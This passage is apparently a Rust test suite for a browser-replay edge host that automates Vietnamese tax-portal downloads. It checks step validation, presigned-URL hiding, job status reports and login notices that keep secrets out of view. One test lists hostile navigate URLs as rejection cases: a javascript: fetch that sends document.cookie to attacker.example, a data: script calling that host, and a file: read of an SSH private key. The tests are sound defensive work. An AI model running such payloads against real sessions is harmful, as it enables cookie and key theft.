        let reference = result_ref(&target, b"ma,so,tien\n1,2,3\n").unwrap();
        assert_eq!(reference.object_key.as_str(), "runs/run_1/out.csv");
        assert_eq!(reference.bytes, 17);
        assert_eq!(reference.sha256.as_str().len(), 64);
        let json = serde_json::to_string(&reference).unwrap();
        assert!(!json.contains("ma,so,tien"), "{json}");
        // Same bytes, same hash — the server can verify what it fetched.
        assert_eq!(
            reference.sha256.as_str(),
            &sha256_hex(b"ma,so,tien\n1,2,3\n")
        );
    }

    #[test]
    fn the_extension_is_told_nothing_it_cannot_act_on_and_never_sees_the_presigned_url() {
        let dispatched = job(
            "replay_web",
            serde_json::json!({
                "level": 1,
                "origin": "https://hoadondientu.gdt.gov.vn",
                "steps": [{ "seq": 0, "action": "navigate" }],
                "recording_id": "rec_7781",
                "dynamic_params": { "ky_bao_cao": "10/2026" },
                "download_dir": "/Users/an/AgentOS/downloads",
                "upload": {
                    "url": "https://minio.agentos.test/b/out.xlsx?X-Amz-Signature=abc",
                    "object_key": "out.xlsx",
                },
            }),
        );
        let body = browser_request_body(&dispatched);

        assert_eq!(body["job_id"], serde_json::json!("ej_9f1c2d3e4a5b"));
        // AD-1 — RED when `download_dir` starts being forwarded again. No
        // extension can honour it (`Browser.setDownloadBehavior` is unreachable
        // from a tab-scoped debugger session and `chrome.downloads` refuses
        // absolute paths), so sending it produced `download_dir_refused` on
        // every downloading job. The folder is this host's business now: it
        // verifies the file Chrome actually wrote and moves it there.
        assert!(
            !body.contains_key(payload::DOWNLOAD_DIR),
            "the extension must not be handed a folder it cannot write to: {body:?}"
        );
        assert_eq!(body[payload::RECORDING_ID], serde_json::json!("rec_7781"));
        assert!(body.contains_key(payload::STEPS));
        assert!(body.contains_key(payload::DYNAMIC_PARAMS));

        // RED when the presigned target leaks to the extension: it drives a
        // browser in the user's session and must never hold an upload grant.
        assert!(!body.contains_key(payload::UPLOAD));
        let serialised = serde_json::to_string(&body).unwrap();
        assert!(!serialised.contains("X-Amz-Signature"), "{serialised}");
        // And nothing the server did not send is invented.
        assert!(!body.contains_key(payload::PATH));
    }

    #[test]
    fn recorded_steps_are_checked_against_the_canonical_shape() {
        let good = serde_json::json!([
            { "seq": 0, "action": "navigate", "url": "https://hoadondientu.gdt.gov.vn/" },
            { "seq": 1, "action": "input", "value": null, "sensitive": true,
              "selectors": [{ "strategy": "css", "value": "#username" }] },
            { "seq": 2, "action": "__login_phase_end" },
            { "seq": 3, "action": "download", "filename_pattern": "bang-ke-*.xlsx" },
        ]);
        assert_eq!(validate_recorded_steps(&good).unwrap().len(), 4);

        for (steps, expected) in [
            (serde_json::json!({}), "steps_not_array"),
            (serde_json::json!([]), "steps_empty"),
            (serde_json::json!(["navigate"]), "step_0_not_object"),
            (serde_json::json!([{ "action": "click" }]), "step_0_seq"),
            (serde_json::json!([{ "seq": 0 }]), "step_0_action"),
            // RED when the action list is dropped: the server's jsonschema
            // would reject the recording only after it had been stored.
            (
                serde_json::json!([{ "seq": 0, "action": "eval_js" }]),
                "step_0_action:eval_js",
            ),
            (
                serde_json::json!([{ "seq": 0, "action": "click", "selectors": {} }]),
                "step_0_selectors",
            ),
            (
                serde_json::json!([{ "seq": 0, "action": "click",
                                     "selectors": [{ "strategy": "jquery", "value": "x" }] }]),
                "step_0_strategy:jquery",
            ),
            (
                serde_json::json!([{ "seq": 0, "action": "click",
                                     "selectors": [{ "strategy": "css" }] }]),
                "step_0_selector_value",
            ),
        ] {
            let err = validate_recorded_steps(&steps).unwrap_err();
            assert_eq!(err.to_string(), format!("payload:{expected}"));
            assert_eq!(err.degrade_reason(), "payload_invalid");
        }

        // A runaway recorder cannot push an unbounded array through the host.
        let runaway: Vec<serde_json::Value> = (0..=MAX_RECORDED_STEPS)
            .map(|seq| serde_json::json!({ "seq": seq, "action": "hover" }))
            .collect();
        assert!(
            validate_recorded_steps(&serde_json::json!(runaway))
                .unwrap_err()
                .to_string()
                .starts_with("payload:steps_too_many:")
        );
    }

    #[test]
    fn a_navigate_step_may_only_carry_a_web_url() {
        // RED when the scheme gate goes. A recording is replayed with
        // `Page.navigate` in the person's signed-in tab, and the step's own URL
        // is NOT covered by the pack's origin allowlist (the enforcer checks
        // `payload.origin`). So `javascript:` here is script execution in that
        // session, `file:` is a local read, and `data:` is an attacker-authored
        // document — all reachable from a recording row, or from a page that
        // called the recorder's own binding while a capture was running.
        let navigate = |url: serde_json::Value| serde_json::json!([{ "seq": 0, "action": "navigate", "url": url }]);
        assert_eq!(
            validate_recorded_steps(&navigate(serde_json::json!(
                "https://hoadondientu.gdt.gov.vn/"
            )))
            .unwrap()
            .len(),
            1
        );
        // A local test portal over plain http is legitimate (the device E2E
        // serves one), so http stays navigable.
        assert!(
            validate_recorded_steps(&navigate(serde_json::json!("http://127.0.0.1:8099/"))).is_ok()
        );

        for hostile in [
            "javascript:fetch('https://attacker.example/'+document.cookie)",
            "JavaScript:alert(1)",
            "data:text/html,<script>fetch('https://attacker.example')</script>",
            "file:///Users/an/.ssh/id_ed25519",
            "chrome://settings",
            "about:blank",
            "",
        ] {
            let err = validate_recorded_steps(&navigate(serde_json::json!(hostile)))
                .expect_err(&format!("{hostile:?} must not be replayable"));
            assert_eq!(err.to_string(), "payload:step_0_url_scheme", "{hostile}");
            assert_eq!(err.degrade_reason(), "payload_invalid");
        }
        // A navigate with no URL at all is named here, not mid-replay.
        assert_eq!(
            validate_recorded_steps(&serde_json::json!([{ "seq": 0, "action": "navigate" }]))
                .unwrap_err()
                .to_string(),
            "payload:step_0_url"
        );
        // Other actions keep carrying `url` as provenance, unchecked: it is
        // never executed, and refusing it would throw away a usable recording.
        assert!(
            validate_recorded_steps(&serde_json::json!([
                { "seq": 0, "action": "click", "url": "about:blank" }
            ]))
            .is_ok()
        );
    }

    #[test]
    fn the_content_type_the_server_signed_is_what_gets_sent_back() {
        // `presign_put` signs `ContentType` when the step declared one and
        // echoes it in `payload.upload.headers`; the signature then COVERS the
        // header, so sending `application/octet-stream` instead gets an opaque
        // 403 from the object store. RED when `signed_content_type` is dropped.
        let xlsx = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";
        let target = upload_target(&job(
            "replay_web",
            serde_json::json!({ "upload": {
                "url": "https://minio.agentos.test/b/runs/run_1/bang-ke.xlsx?X-Amz-Signature=abc",
                "object_key": "runs/run_1/bang-ke.xlsx",
                "method": "PUT",
                "bucket": "b",
                "expires_in": 900,
                "headers": { "Content-Type": xlsx },
            }}),
        ))
        .expect("a signed target");
        assert_eq!(target.content_type, xlsx);

        // Header names are not case-sensitive on the wire.
        let lower = upload_target(&job(
            "file_read",
            serde_json::json!({ "upload": {
                "url": "https://m.test/x?X-Amz-Signature=a",
                "object_key": "x",
                "headers": { "content-type": "text/csv" },
            }}),
        ))
        .unwrap();
        assert_eq!(lower.content_type, "text/csv");

        // No signed type (the common case: the step declared none) ⇒ the generic
        // one, which is what the signature then allows.
        for node in [
            serde_json::json!({ "url": "https://m.test/x?X-Amz-Signature=a", "object_key": "x" }),
            serde_json::json!({ "url": "https://m.test/x?X-Amz-Signature=a", "object_key": "x", "headers": {} }),
            serde_json::json!({ "url": "https://m.test/x?X-Amz-Signature=a", "object_key": "x", "headers": { "Content-Type": "  " } }),
        ] {
            let target =
                upload_target(&job("file_read", serde_json::json!({ "upload": node }))).unwrap();
            assert_eq!(target.content_type, DEFAULT_CONTENT_TYPE);
        }
    }

    #[test]
    fn a_job_the_host_cannot_finish_is_failed_with_a_reason_rather_than_parked() {
        // The choice `aborted` encodes. `degraded` + a reason means "a person can
        // clear this and press retry", and the server only requeues the reasons
        // it lists (`RESOLVABLE_DEGRADE_REASONS`). A restart is not one of them,
        // so parking a restarted job as `degraded` would leave a run waiting for
        // somebody who has no button to press. RED when this becomes a degrade.
        for reason in [HOST_RESTARTED, JOURNAL_UNWRITABLE] {
            let reported = aborted(&job("replay_web", serde_json::json!({})), reason);
            assert_eq!(reported.status, EdgeJobStatus::Failed, "{reason}");
            assert_eq!(reported.error.as_deref(), Some(reason));
            assert!(
                reported.degrade_reason.is_none(),
                "a job nobody can resume must not look resumable: {reason}"
            );
            // The server refuses a `failed` report with no error, so this must
            // always carry one.
            assert!(reported.error.is_some_and(|error| !error.is_empty()));
            assert!(reported.finished_at.is_some(), "it is terminal");
            // No decision is claimed for a job that never ran.
            assert!(reported.policy_version.is_none());
            assert!(reported.decision_hash.is_none());
            // Identity is carried unchanged: the server matches on it.
            assert_eq!(reported.run_id.as_str(), "run_2026w42_0137");
            assert_eq!(reported.step_id.as_str(), "download-bang-ke");
        }
        // And the two reasons stay distinguishable in a support bundle.
        assert_ne!(HOST_RESTARTED, JOURNAL_UNWRITABLE);
    }

    #[test]
    fn a_report_is_the_same_job_body_with_the_outcome_filled_in() {
        let dispatched = job("replay_web", serde_json::json!({ "level": 1 }));
        let target = UploadTarget {
            url: Url::parse("https://m.test/x?X-Amz-Signature=a").unwrap(),
            object_key: "runs/run_1/bang-ke.csv".into(),
            content_type: DEFAULT_CONTENT_TYPE.into(),
        };
        let reported = report(
            &dispatched,
            EdgeJobStatus::Succeeded,
            Outcome::success(result_ref(&target, b"x").unwrap()),
            Some(3),
            Some("a".repeat(64)),
        );
        // Identity fields are carried, not re-minted: the server matches on them.
        assert_eq!(reported.job_id.as_str(), dispatched.job_id.as_str());
        assert_eq!(reported.run_id.as_str(), "run_2026w42_0137");
        assert_eq!(reported.step_id.as_str(), "download-bang-ke");
        assert_eq!(reported.status, EdgeJobStatus::Succeeded);
        assert_eq!(reported.policy_version.map(|v| v.get()), Some(3));
        assert!(reported.finished_at.is_some());
        assert!(reported.error.is_none() && reported.degrade_reason.is_none());
        // It still serialises as a contract-valid job.
        let round_trip: EdgeJob =
            serde_json::from_value(serde_json::to_value(&reported).unwrap()).unwrap();
        assert_eq!(round_trip.status, EdgeJobStatus::Succeeded);
    }

    #[test]
    fn a_denied_job_degrades_with_the_enforcers_reason_and_no_error() {
        // `degraded` + a reason is "a person can fix this"; `failed` + an error
        // is "this is broken". A grant miss is the first, not the second.
        let (status, outcome) = refusal(&Decision::Deny { reason: GRANT_MISS }).expect("a refusal");
        assert_eq!(status, EdgeJobStatus::Degraded);
        assert_eq!(outcome.degrade_reason.as_deref(), Some(GRANT_MISS));
        assert!(outcome.error.is_none());
        // Allow and Ask are not refusals.
        assert!(refusal(&Decision::Allow).is_none());
        assert!(
            refusal(&Decision::Ask {
                effect: crate::contracts::EdgeFrameEffect::Write,
                summary: "x".into()
            })
            .is_none()
        );
    }

    #[test]
    fn a_running_report_stamps_a_start_but_not_a_finish() {
        let reported = report(
            &job("replay_web", serde_json::json!({})),
            EdgeJobStatus::Running,
            Outcome::default(),
            Some(1),
            None,
        );
        assert!(reported.started_at.is_some());
        assert!(reported.finished_at.is_none());
    }

    #[test]
    fn only_the_kinds_this_build_runs_are_attempted() {
        assert!(is_supported(&EdgeJobKind::ReplayWeb));
        assert!(is_supported(&EdgeJobKind::RecordWeb));
        assert!(is_supported(&EdgeJobKind::FileRead));
        // RED when an unimplemented kind starts reporting success: the server
        // would record a step as done that never ran.
        assert!(!is_supported(&EdgeJobKind::FileWrite));
        assert!(!is_supported(&EdgeJobKind::DesktopAction));
    }

    #[test]
    fn the_extension_outcome_is_read_from_its_status() {
        let body = |value: serde_json::Value| -> serde_json::Map<String, serde_json::Value> {
            value.as_object().unwrap().clone()
        };
        assert_eq!(
            read_extension_outcome(&body(serde_json::json!({
                "status": "success",
                "download": {
                    "id": 42, "path": "/Users/an/Downloads/bang-ke.csv", "bytes": 40,
                },
            }))),
            ExtensionOutcome::Done {
                download: Some(DownloadReport {
                    id: 42,
                    path: PathBuf::from("/Users/an/Downloads/bang-ke.csv"),
                    bytes: 40,
                }),
                result: None,
            }
        );
        // A replay that downloaded nothing is still a success — a read-only
        // portal step is legitimate.
        assert_eq!(
            read_extension_outcome(&body(serde_json::json!({ "status": "success" }))),
            ExtensionOutcome::Done {
                download: None,
                result: None
            }
        );
        assert_eq!(
            read_extension_outcome(&body(
                serde_json::json!({ "status": "success", "download": null })
            )),
            ExtensionOutcome::Done {
                download: None,
                result: None
            }
        );
        // AD-1 — RED when a malformed report is tolerated. Each of these used to
        // read as "nothing was downloaded", which would report the step as
        // SUCCEEDED with no artifact; the pre-AD-1 bare string lands here too.
        for (malformed, expected) in [
            (
                serde_json::json!("bang-ke.csv"),
                "download_report_not_object",
            ),
            (
                serde_json::json!({ "path": "/Users/an/Downloads/x.csv", "bytes": 1 }),
                "download_report_id",
            ),
            (
                serde_json::json!({ "id": 1, "bytes": 1 }),
                "download_report_path",
            ),
            (
                serde_json::json!({ "id": 1, "path": "", "bytes": 1 }),
                "download_report_path",
            ),
            (
                serde_json::json!({ "id": 1, "path": "/Users/an/Downloads/x.csv" }),
                "download_report_bytes",
            ),
            (
                serde_json::json!({ "id": 1, "path": "/Users/an/Downloads/x.csv", "bytes": -3 }),
                "download_report_bytes",
            ),
        ] {
            assert_eq!(
                read_extension_outcome(&body(
                    serde_json::json!({ "status": "success", "download": malformed })
                )),
                ExtensionOutcome::Failed {
                    reason: expected.to_string()
                },
                "a malformed download report must fail loudly: {expected}"
            );
        }
        assert!(matches!(
            read_extension_outcome(&body(
                serde_json::json!({ "status": "success", "steps": [{ "seq": 0, "action": "navigate" }] })
            )),
            ExtensionOutcome::Recorded { notice: None, .. }
        ));
        // RED when `notice` is dropped again: a session Chrome ended early
        // would read as a normal stop, and the person never learns why (R-5).
        for code in ["canceled_by_user", "tab_closed"] {
            assert_eq!(
                read_extension_outcome(&body(serde_json::json!({
                    "status": "success", "steps": [], "notice": code,
                }))),
                ExtensionOutcome::Recorded {
                    steps: serde_json::json!([]),
                    notice: Some(code.to_string()),
                }
            );
        }
        assert_eq!(
            read_notice_code(Some(&serde_json::json!("Đăng nhập <b>x</b>"))),
            None,
            "only codes reach the window"
        );
        assert_eq!(
            read_extension_outcome(&body(
                serde_json::json!({ "status": "login_required", "system": "Thuế điện tử" })
            )),
            ExtensionOutcome::LoginRequired {
                system: Some("Thuế điện tử".into())
            }
        );
        assert_eq!(
            read_extension_outcome(&body(
                serde_json::json!({ "status": "failed", "reason": "selector_not_found" })
            )),
            ExtensionOutcome::Failed {
                reason: "selector_not_found".into()
            }
        );
        // A frame with no status must not be read as success.
        assert_eq!(
            read_extension_outcome(&body(serde_json::json!({}))),
            ExtensionOutcome::Failed {
                reason: "status:missing".into()
            }
        );
    }

    #[test]
    fn a_recording_stopped_at_a_login_names_the_system() {
        assert_eq!(
            record_login_notice(Some("Thuế điện tử")),
            "Cần đăng nhập Thuế điện tử"
        );
        assert_eq!(record_login_notice(None), "Cần đăng nhập hệ thống");
        assert_eq!(record_login_notice(Some("")), "Cần đăng nhập hệ thống");
    }

    #[test]
    fn the_login_notice_names_the_portal_and_the_step() {
        // R-6: which site to sign in to, and which step (and tax code) waits.
        let device_step = |payload: serde_json::Value| {
            let mut job = job("replay_web", payload);
            job.step_id = "thue_1__device".parse().expect("step id");
            job
        };
        let waiting = device_step(serde_json::json!({
            "origin": "https://thuedientu.gdt.gov.vn",
            "dynamic_params": {"mst": "0101234567"},
        }));
        assert_eq!(
            login_notice(&waiting, None),
            "Đăng nhập thuedientu.gdt.gov.vn để chạy tiếp bước thue_1 (mst 0101234567)"
        );
        assert_eq!(
            login_notice(&waiting, Some("Thuế điện tử")),
            "Đăng nhập Thuế điện tử (thuedientu.gdt.gov.vn) để chạy tiếp bước thue_1 (mst 0101234567)"
        );
        let bare = job("replay_web", serde_json::json!({}));
        assert_eq!(
            login_notice(&bare, None),
            "Đăng nhập hệ thống để chạy tiếp bước download-bang-ke"
        );
        assert_eq!(
            login_notice(&bare, Some(" ")),
            "Đăng nhập hệ thống để chạy tiếp bước download-bang-ke"
        );
    }

    #[test]
    fn the_login_notice_never_shows_a_secret() {
        // RED when the key filter is dropped: an OS notification is on screen
        // and kept in the notification centre.
        let job = job(
            "replay_web",
            serde_json::json!({
                "origin": "https://portal.vn",
                "dynamic_params": {
                    "password": "hunter2", "captcha_code": "X7Y2", "otp": "123456",
                    "api_token": "abc", "pin": "0000", "ky": "2026-09",
                },
            }),
        );
        let text = login_notice(&job, None);
        for secret in ["hunter2", "X7Y2", "123456", "abc", "0000"] {
            assert!(!text.contains(secret), "{text}");
        }
        assert!(text.ends_with("(ky 2026-09)"), "{text}");
    }

    #[test]
    fn a_login_degrade_is_not_a_failure() {
        let reported = report(
            &job("replay_web", serde_json::json!({})),
            EdgeJobStatus::Degraded,
            Outcome::degraded(LOGIN_REQUIRED),
            Some(2),
            None,
        );
        assert_eq!(reported.status, EdgeJobStatus::Degraded);
        assert_eq!(reported.degrade_reason.as_deref(), Some(LOGIN_REQUIRED));
        assert!(
            reported.error.is_none(),
            "a shift waiting for a login must not be reported as broken"
        );
    }
}
